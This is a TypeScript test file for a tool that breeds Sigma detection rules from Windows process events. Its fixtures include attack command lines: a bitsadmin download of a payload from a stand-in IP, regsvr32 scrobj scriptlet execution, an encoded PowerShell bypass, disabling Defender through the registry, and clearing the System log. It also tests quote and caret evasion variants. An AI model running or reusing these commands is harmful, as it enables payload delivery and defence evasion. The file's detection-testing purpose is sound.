// Round 3: the atom policy (harness and one-run strings never become conditions; parents are
// context), behaviour anchors, the quote and parent mutation families, the insertion-tolerant
// maturation operator, dose semantics (relatedness, gate-only counting, gate-only signing), the
// evasion class, process trees, and the verify CLI on an unsigned certificate. Fixture events are
// hand-written and labelled as fixtures; the corpus checks run only when data/corpus is present.
import { existsSync, mkdtempSync, readFileSync, rmSync, writeFileSync } from "node:fs";
import { join } from "node:path";
import { tmpdir } from "node:os";
import { describe, expect, it } from "vitest";
import { compileGene, extractAntigen } from "../src/antigen.ts";
import { createContext } from "../src/context.ts";
import { generateKeyPair } from "../src/cert/index.ts";
import { evasionClass, relatedness, respondDose, doseEvent } from "../src/dose.ts";
import { mutate } from "../src/mutate/index.ts";
import { atomPolicy } from "../src/policy.ts";
import { respond, type ImmuneContext } from "../src/respond.ts";
import { evaluateVariant, memoryFromSummary, type MemoryAntibody } from "../src/secondary.ts";
import { hasAnchor, hasBehaviour, insertionTolerantPattern } from "../src/select/operators.ts";
import { renderRule, type RuleMeta } from "../src/sigma/render.ts";
import { LinearRegex } from "../src/sigma/linre.ts";
import { EventView } from "../src/sigma/view.ts";
import { processTrees, treeCoverage } from "../src/trees.ts";
import type { Genome, ImmuneEvent, ProcEvent } from "../src/types.ts";
import { psEncode } from "../src/util/encoding.ts";
import { splitArgs } from "../src/util/text.ts";
import { fixtureBenign, fixtureIncident, FIXTURE_RULES } from "./fixtures/corpus.ts";
import { fx } from "./fixtures/events.ts";

const ROOT = join(import.meta.dirname, "..", "..");
const ATTACKS = join(ROOT, "data", "corpus", "attacks");
const TRAIN = join(ROOT, "data", "corpus", "benign.train.jsonl");
const HOLDOUT = join(ROOT, "data", "corpus", "benign.holdout.jsonl");
const SIGMAHQ = join(ROOT, "data", "rules", "sigmahq");
const haveCorpus = existsSync(ATTACKS) && existsSync(TRAIN) && existsSync(HOLDOUT) && existsSync(SIGMAHQ);

const train = fixtureBenign(180, "train");
const holdout = fixtureBenign(90, "holdout", 3);
const selfViews = train.map((e) => new EventView(e));
const LOOSE_GATE = { seedRecallMin: 1, mutantRecallMin: 0.7, minMutantsTested: 10, requireEveryFamilyReported: true, holdoutHitsMax: 0, holdoutMinEvents: 50, requireNewCoverage: true, runtimeShareMax: 1000 };

async function collect<T>(gen: AsyncGenerator<ImmuneEvent, T>): Promise<{ events: ImmuneEvent[]; summary: T }> {
  const events: ImmuneEvent[] = [];
  for (;;) {
    const r = await gen.next();
    if (r.done) return { events, summary: r.value };
    events.push(r.value);
  }
}

/** Fixture: the Atomic Red Team regsvr32 scriptlet test as it is logged (cmd.exe wrapper started by the harness PowerShell). */
const regsvr32Wrapper = (): ProcEvent =>
  fx({
    id: "fixture-art-regsvr32",
    Image: "C:\\Windows\\System32\\cmd.exe",
    OriginalFileName: "Cmd.Exe",
    CommandLine: '"C:\\Windows\\system32\\cmd.exe" /c "C:\\Windows\\system32\\regsvr32.exe /s /u /i:C:\\AtomicRedTeam\\atomics\\T1218.010\\src\\RegSvr32.sct scrobj.dll" ',
    ParentImage: "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
    ParentCommandLine: '"C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe" ',
    User: "FIXTURE\\alice",
    Computer: "FIXTURE-HOST-A",
  }, "attack");

/** Fixture: the encoded PowerShell test that prints Hello World. */
const helloWorld = (): ProcEvent =>
  fx({
    id: "fixture-hello-world",
    Image: "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
    OriginalFileName: "PowerShell.EXE",
    CommandLine: `powershell.exe  -Exec bypass -enc ${psEncode('Write-Host "Hello World"')}`,
    ParentImage: "C:\\Windows\\System32\\cmd.exe",
  }, "attack");

/** Fixture: bitsadmin downloading through /transfer (the dose scene's attack shape). */
const bitsadmin = (cmd = "bitsadmin.exe  /transfer /Download /priority Foreground https://198.51.100.7/payload.md C:\\Users\\alice\\AppData\\Local\\Temp\\flag.ps1"): ProcEvent =>
  fx({ id: "fixture-bitsadmin", Image: "C:\\Windows\\System32\\bitsadmin.exe", OriginalFileName: "bitsadmin.exe", CommandLine: cmd, ParentImage: "C:\\Windows\\System32\\cmd.exe", User: "FIXTURE\\alice" }, "attack");

describe("atom policy: harness and one-run strings never become rule atoms", () => {
  it("excludes the emulation harness with a reason", () => {
    for (const [v, id] of [
      ["atomics", "harness.atomic-red-team"],
      ["AtomicRedTeam", "harness.atomic-red-team"],
      ["Invoke-AtomicTest", "harness.atomic-red-team"],
      ["At0micStrong", "harness.atomic-red-team"],
      ["redcanaryco", "harness.red-canary"],
      ["T1218.010", "harness.technique-id"],
      ["T1053_005_OnLogon", "harness.technique-id"],
      ["wardog", "harness.otrf-lab"],
      ["calc.exe", "harness.stand-in-payload"],
      ["Hello", "harness.test-string"],
      ["World", "harness.test-string"],
    ] as const) {
      const p = atomPolicy("CommandLine", v, null);
      expect(p.action, v).toBe("exclude");
      expect(p.rule?.id, v).toBe(id);
      expect(p.rule!.reason.length).toBeGreaterThan(30);
    }
  });

  it("excludes one-run details and keeps behaviour", () => {
    expect(atomPolicy("CommandLine", "https://198.51.100.7/a.ps1", null).rule?.id).toBe("one-run.url");
    expect(atomPolicy("CommandLine", "10.10.10.5", null).rule?.id).toBe("one-run.host");
    expect(atomPolicy("CommandLine", "C:\\Users\\alice\\AppData\\Local\\Temp\\x.ps1", null).rule?.id).toBe("one-run.user-path");
    expect(atomPolicy("CommandLine", "%temp%\\x.ps1", null).rule?.id).toBe("one-run.user-path");
    expect(atomPolicy("CommandLine", "dsdfsiuhsdrfsawgfds", null).rule?.id).toBe("one-run.random-name");
    for (const v of ["/transfer", "scrobj.dll", "DownloadString", "Net.WebClient", "DisableAntiSpyware", "schtasks", "-urlcache"]) {
      expect(atomPolicy("CommandLine", v, null).action, v).toBe("allow");
    }
  });

  it("treats parents as context: a launcher parent is excluded, any other parent can join but never anchor", () => {
    expect(atomPolicy("ParentImage", "\\powershell.exe", null)).toMatchObject({ action: "exclude", rule: { id: "context.launcher-parent" } });
    expect(atomPolicy("ParentImage", "\\cmd.exe", null)).toMatchObject({ action: "exclude", rule: { id: "context.launcher-parent" } });
    expect(atomPolicy("ParentImage", "\\WINWORD.EXE", null)).toMatchObject({ action: "context", rule: { id: "context.parent" } });
    const parentOnly: Genome = { clauses: [{ genes: [{ field: "OriginalFileName", modifiers: [], values: ["RUNDLL32.EXE"] }] }, { genes: [{ field: "ParentImage", modifiers: ["endswith"], values: ["\\WINWORD.EXE"] }] }] };
    expect(hasBehaviour(parentOnly)).toBe(false);
  });

  it("marks generic syntax so it can never anchor a rule", () => {
    for (const v of ["REG_DWORD", "/f", "-ExecutionPolicy", "-ExecutionP", "Bypass", "HKLM", "add", ".ps1", "-Force", "Foreground"]) {
      expect(atomPolicy("CommandLine", v, null).action, v).toBe("penalise");
    }
    const generic: Genome = { clauses: [{ genes: [{ field: "Image", modifiers: ["endswith"], values: ["\\reg.exe"] }] }, { genes: [{ field: "CommandLine", modifiers: ["contains"], values: ["REG_DWORD"] }] }] };
    expect(hasBehaviour(generic)).toBe(true);
    expect(hasAnchor(generic, [fx({ Image: "C:\\Windows\\System32\\reg.exe", CommandLine: 'reg add "HKLM\\Software\\Policies\\Microsoft\\Windows Defender" /v DisableAntiSpyware /t REG_DWORD /d 1 /f' })])).toBe(false);
  });

  it("never offers the T1218.010 harness folder, the harness parent or the payload path as atoms", () => {
    const ag = extractAntigen({ seeds: [regsvr32Wrapper()], self: selfViews });
    const values = ag.atoms.map((a) => a.value.toLowerCase());
    expect(values.some((v) => v.includes("atomic"))).toBe(false);
    expect(values.some((v) => v.includes("t1218"))).toBe(false);
    expect(ag.atoms.some((a) => a.field === "ParentImage")).toBe(false);
    expect(values).toContain("scrobj.dll");
    expect(values).toContain("regsvr32");
    expect(ag.lint.some((l) => l.rule === "harness.atomic-red-team")).toBe(true);
    expect(ag.lint.some((l) => l.rule === "context.launcher-parent")).toBe(true);
  });

  it("never offers the T1059.001 test string (Hello) as an atom: string literals of a script are the payload's data", () => {
    const ag = extractAntigen({ seeds: [helloWorld()], self: selfViews });
    const values = ag.atoms.map((a) => a.value.toLowerCase());
    expect(values.some((v) => v.includes("hello") || v.includes("world"))).toBe(false);
    expect(values).toContain("write-host");
    expect(ag.lint.some((l) => l.value === "Hello" && (l.rule === "one-run.script-literal" || l.rule === "harness.test-string"))).toBe(true);
  });
});

describe("quote and parent mutation families", () => {
  const SEEDS = Array.from({ length: 30 }, (_, i) => 101 + i * 7919);
  it("quote: the C runtime reads back exactly the same arguments, only for programs measured to accept it", () => {
    const e = bitsadmin();
    const ms = SEEDS.map((s) => mutate(e, "quote", s)).filter((m) => m.applicable);
    expect(ms.length).toBeGreaterThan(10);
    for (const m of ms) {
      expect(m.event.CommandLine).toContain('"');
      expect(splitArgs(m.event.CommandLine).map((a) => a.value)).toEqual(splitArgs(e.CommandLine).map((a) => a.value));
      expect(m.reason).toMatch(/C runtime/);
    }
    for (const [img, cmd] of [
      ["C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe", "powershell.exe -nop -c Get-Date"],
      ["C:\\Windows\\System32\\cmd.exe", "cmd.exe /c whoami /all"],
      ["C:\\Windows\\System32\\wbem\\WMIC.exe", "wmic process list"],
      ["C:\\Windows\\System32\\msiexec.exe", "msiexec /i x.msi /qn"],
    ] as const) {
      expect(SEEDS.some((s) => mutate(fx({ Image: img, CommandLine: cmd }), "quote", s).applicable), img).toBe(false);
    }
  });

  it("parent: relaunches from another launcher, changes only the parent, and never applies to an application parent", () => {
    const e = regsvr32Wrapper();
    const ms = SEEDS.map((s) => mutate(e, "parent", s)).filter((m) => m.applicable);
    expect(ms.length).toBeGreaterThan(5);
    for (const m of ms) {
      expect(m.event.CommandLine).toBe(e.CommandLine);
      expect(m.event.Image).toBe(e.Image);
      expect(m.edits.every((x) => x.field === "ParentImage" || x.field === "ParentCommandLine")).toBe(true);
    }
    expect(new Set(ms.map((m) => m.event.ParentImage)).size).toBeGreaterThan(3);
    const office = fx({ Image: "C:\\Windows\\System32\\cmd.exe", CommandLine: "cmd.exe /c whoami", ParentImage: "C:\\Program Files\\Microsoft Office\\root\\Office16\\WINWORD.EXE" });
    expect(SEEDS.some((s) => mutate(office, "parent", s).applicable)).toBe(false);
  });
});

describe("tolerate_insertion: one maturation covers the quote and caret insertion class", () => {
  it("binds every insertion of quotes and carets into the token, runs on the linear engine, and still needs the token", () => {
    const rx = insertionTolerantPattern("/transfer");
    expect(() => new LinearRegex(rx, "i")).not.toThrow();
    const g = compileGene({ field: "CommandLine", modifiers: ["re", "i"], values: [rx] });
    const on = (cmd: string) => g.test(fx({ CommandLine: cmd }));
    for (const ok of ['bitsadmin /tr"ansfer" j', 'bitsadmin /t"r"a"n"s"f"e"r j', 'bitsadmin "/transfer" j', 'bitsadmin /tr""""ansfer j', "cmd /c bitsadmin /tr^ans^fer j", "BITSADMIN /TRANSFER j"]) expect(on(ok), ok).toBe(true);
    for (const no of ["bitsadmin /trans fer j", "bitsadmin /transfe j", "bitsadmin /create j"]) expect(on(no), no).toBe(false);
  });
});

describe("dose semantics", () => {
  const mk = (seed = 4): ImmuneContext => createContext({ seed, benignTrain: train, benignHoldout: holdout, rules: FIXTURE_RULES, gate: LOOSE_GATE });
  const META: RuleMeta = { id: "00000000-0000-4000-8000-0000000000dd", title: "fixture antibody", description: "fixture", author: "fixture", tags: [], level: "medium", falsepositives: [] };
  const antibody = (verdict?: "shadow" | "reject"): MemoryAntibody => {
    const genome: Genome = { clauses: [{ genes: [{ field: "CommandLine", modifiers: ["contains"], values: ["/transfer"] }] }, { genes: [{ field: "OriginalFileName", modifiers: [], values: ["bitsadmin.exe"] }] }] };
    return { yaml: renderRule(META, genome), seeds: [bitsadmin()], ruleId: META.id, genome, ...(verdict ? { verdict } : {}) };
  };

  it("relatedness: normalised variants and renamed values are still the attack; unrelated text and dropped verbs are not", () => {
    const src = bitsadmin();
    const rel = (cmd: string) => relatedness(src, doseEvent(src, cmd));
    expect(rel(src.CommandLine.replace("/transfer", '/tr"ansfer"')).related).toBe(true);
    expect(rel(src.CommandLine.replace("/Download", '/Down"load"')).related).toBe(true);
    expect(rel(src.CommandLine.replace("/Download", "/UpdateJob")).related).toBe(true);
    expect(rel(src.CommandLine.replace("flag.ps1", "flag.txt")).related).toBe(true);
    expect(rel(src.CommandLine.toUpperCase()).related).toBe(true);
    // Round 5: bitsadmin is documented with "/" switches only; a dash spelling (en dash included) is refused, not learned (test/round5.test.ts).
    expect(rel(src.CommandLine.toUpperCase().replace("/TRANSFER", "\u2013TRANSFER")).related).toBe(false);
    expect(rel("C:\\Users\\Public\\b.exe /transfer /j /priority Foreground https://203.0.113.9/x C:\\x.ps1").related).toBe(true);
    const unrelated = rel("notepad.exe C:\\Users\\me\\todo.txt");
    expect(unrelated.related).toBe(false);
    expect(unrelated.reason).toMatch(/^No longer the same attack, not learned/);
    expect(rel(src.CommandLine.replace("/transfer ", "")).related).toBe(false);
  });

  it("names the evasion class", () => {
    const src = bitsadmin().CommandLine;
    expect(evasionClass(src, src.replace("/transfer", '/tr"ansfer"'))).toMatchObject({ classes: ["quote insertion"], families: ["quote"] });
    expect(evasionClass(src, src.replace("/transfer", "/TRANSFER")).families).toEqual(["case"]);
    expect(evasionClass(src, src.replace("/Download", "/Job7")).classes).toContain("other edits");
  });

  it("a rejected antibody never counts as catching anything", () => {
    const src = bitsadmin();
    expect(evaluateVariant(antibody("reject"), src, src.CommandLine).bound).toBe(true);
    expect(evaluateVariant(antibody("reject"), src, src.CommandLine).counts).toBe(false);
    expect(evaluateVariant(antibody("shadow"), src, src.CommandLine).counts).toBe(true);
  });

  it("an unrelated dose returns 'not learned' and never breeds, signs or remembers anything", async () => {
    const kp = generateKeyPair();
    const ctx = { ...mk(), signingKey: kp.secretKey, ledger: [] };
    const { events, summary } = await collect(respondDose(antibody("shadow"), bitsadmin(), "notepad.exe C:\\Users\\me\\todo.txt", ctx));
    expect(summary.outcome).toBe("unrelated");
    expect(summary.message).toMatch(/^No longer the same attack, not learned/);
    expect(summary.memory).toBeNull();
    expect(summary.summary).toBeNull();
    expect(events.some((e) => e.type === "candidate_born" || e.type === "certificate" || e.type === "winner")).toBe(false);
  });

  it("a related dose that slips is matured with its evasion class learned (never held out)", async () => {
    const src = bitsadmin();
    const { summary } = await collect(respondDose(antibody("shadow"), src, src.CommandLine.replace("/transfer", '/tr"ansfer"'), mk()));
    expect(summary.verdict.counts).toBe(false);
    expect(summary.relation.related).toBe(true);
    expect(summary.evasion?.families).toEqual(["quote"]);
    expect(summary.summary?.secondary.learnedFamilies).toEqual(["quote"]);
    expect(summary.summary?.body?.seeds.heldOutFamily).not.toBe("quote");
    expect(summary.summary?.body?.lineage?.learnedFamilies).toEqual(["quote"]);
  });

  it("only a rule the gate releases to shadow is signed", async () => {
    const kp = generateKeyPair();
    const strict = { ...LOOSE_GATE, holdoutMinEvents: 1_000_000 };
    const ctx = createContext({ seed: 1, benignTrain: train, benignHoldout: holdout, rules: FIXTURE_RULES, gate: strict, signingKey: kp.secretKey });
    const { events, summary } = await collect(respond(fixtureIncident(), ctx));
    expect(summary.verdict).toBe("reject");
    expect(summary.certificate).toBeNull();
    const cert = events.find((e) => e.type === "certificate");
    expect(cert).toMatchObject({ certificate: null, unsignedReason: expect.stringMatching(/only rules the gate releases to shadow are signed/) });
    expect(memoryFromSummary(summary)?.verdict).toBe("reject");
  });
});

describe("process trees", () => {
  it("links events by ProcessGuid and counts misses covered one process later", () => {
    const parent = fx({ id: "t-a", ProcessGuid: "{A}", ParentProcessGuid: "{P}", CommandLine: 'cmd.exe /c "regsvr32 /s /i:x scrobj.dll"' });
    const child = fx({ id: "t-b", ProcessGuid: "{B}", ParentProcessGuid: "{A}", CommandLine: "regsvr32 /s /i:x scrobj.dll" });
    const grandchild = fx({ id: "t-c", ProcessGuid: "{C}", ParentProcessGuid: "{B}", CommandLine: "conhost.exe" });
    const lone = fx({ id: "t-d", ProcessGuid: "{D}", ParentProcessGuid: "{Q}", CommandLine: "wevtutil cl System" });
    const trees = processTrees([grandchild, child, parent, lone]);
    expect(trees.map((t) => t.events.map((e) => e.id))).toEqual([["t-a", "t-b", "t-c"], ["t-d"]]);
    const cov = treeCoverage([parent, child, grandchild, lone], (e) => e.id === "t-b");
    expect(cov).toMatchObject({ trees: 2, treesCovered: 1, fullyCovered: false, missedWithCaughtDescendant: 1, missedInUncoveredTrees: 1 });
  });
});

describe("worker: an unrelated dose is not learned", () => {
  it("replies evaluated then not_learned, and runs no response", async () => {
    const sent: { type: string; [k: string]: unknown }[] = [];
    let handler: ((ev: { data: unknown }) => Promise<void>) | null = null;
    (globalThis as unknown as { self: unknown }).self = {
      addEventListener: (_t: string, fn: (ev: { data: unknown }) => Promise<void>) => (handler = fn),
      postMessage: (m: { type: string }) => sent.push(m),
    };
    // Each test file runs in its own module context, so this import registers a fresh handler.
    await import("../src/worker.ts");
    const send = async (data: unknown) => handler!({ data });
    await send({ type: "init", benignTrain: train, benignHoldout: holdout, rules: FIXTURE_RULES, seed: 2 });
    const META: RuleMeta = { id: "00000000-0000-4000-8000-0000000000ee", title: "fixture antibody", description: "fixture", author: "fixture", tags: [], level: "medium", falsepositives: [] };
    const genome: Genome = { clauses: [{ genes: [{ field: "CommandLine", modifiers: ["contains"], values: ["/transfer"] }] }, { genes: [{ field: "OriginalFileName", modifiers: [], values: ["bitsadmin.exe"] }] }] };
    await send({ type: "memory", memory: { yaml: renderRule(META, genome), seeds: [bitsadmin()], ruleId: META.id, genome, verdict: "shadow" } });
    const n = sent.length;
    await send({ type: "dose", reqId: 3, commandLine: "notepad.exe C:\\Users\\me\\todo.txt" });
    const after = sent.slice(n);
    expect(after.map((m) => m.type)).toEqual(["evaluated", "not_learned"]);
    expect((after[1] as unknown as { reason: string }).reason).toMatch(/^No longer the same attack, not learned/);
  });
});

describe("verify CLI on an unsigned certificate", () => {
  it("says it is unsigned and exits non-zero", async () => {
    const { runVerify } = await import("../src/cli/verify.ts");
    const dir = mkdtempSync(join(tmpdir(), "mithridate-verify-"));
    try {
      const p = join(dir, "unsigned.json");
      writeFileSync(p, JSON.stringify({ unsigned: true, body: { gate: { verdict: "reject" } } }));
      const logs: string[] = [];
      const orig = console.log;
      console.log = (...a: unknown[]) => void logs.push(a.join(" "));
      let code: number;
      try {
        code = runVerify([p], {});
      } finally {
        console.log = orig;
      }
      expect(code).toBe(3);
      expect(logs.join("\n")).toMatch(/^UNSIGNED/);
    } finally {
      rmSync(dir, { recursive: true, force: true });
    }
  });
});

describe.skipIf(!haveCorpus)("on the real corpus (data/corpus): the review's two artifacts cannot come back", () => {
  // One context for both checks (loading the corpus and compiling SigmaHQ is the expensive part).
  let shared: ImmuneContext | null = null;
  const realContext = async (): Promise<ImmuneContext> => {
    if (shared) return shared;
    const { loadCorpus } = await import("../src/cli/corpus.ts");
    const corpus = loadCorpus();
    shared = createContext({ seed: 1, benignTrain: corpus.train, benignHoldout: corpus.holdout, rules: corpus.ruleset });
    return shared;
  };
  it("T1218.010 regsvr32-scrobj: no rule fires on 'atomics' or anchors on the harness PowerShell parent", async () => {
    const { readJsonl } = await import("../src/cli/io.ts");
    const ctx = await realContext();
    const incident = readJsonl(join(ATTACKS, "T1218.010__regsvr32-scrobj.jsonl"));
    const { events, summary } = await collect(respond(incident, { ...ctx, benchmarkKnown: true }));
    const antigen = events.find((e) => e.type === "antigen") as Extract<ImmuneEvent, { type: "antigen" }>;
    expect(antigen.atoms.some((a) => /at[o0]mic|t1218/i.test(a.value))).toBe(false);
    expect(antigen.atoms.some((a) => a.field === "ParentImage" && /powershell/i.test(a.value))).toBe(false);
    expect(summary.yaml).not.toBeNull();
    const detection = summary.yaml!.slice(summary.yaml!.indexOf("detection:"));
    expect(detection).not.toMatch(/atomic/i);
    expect(detection).not.toMatch(/ParentImage/);
    expect(detection).toMatch(/CommandLine/);
  }, 120_000);

  it("T1059.001 encoded-powershell: 'Hello' is never an atom and never in the rule", async () => {
    const { readJsonl } = await import("../src/cli/io.ts");
    const ctx = await realContext();
    const incident = readJsonl(join(ATTACKS, "T1059.001__encoded-powershell.jsonl"));
    const { events, summary } = await collect(respond(incident, { ...ctx, benchmarkKnown: true }));
    const antigen = events.find((e) => e.type === "antigen") as Extract<ImmuneEvent, { type: "antigen" }>;
    expect(antigen.atoms.some((a) => /hello|world/i.test(a.value))).toBe(false);
    if (summary.yaml) expect(summary.yaml).not.toMatch(/hello/i);
    expect(readFileSync(join(ATTACKS, "T1059.001__encoded-powershell.jsonl"), "utf8")).toContain("VwByAGkAdABlAC0ASABvAHMAdAAg");
  }, 120_000);
});
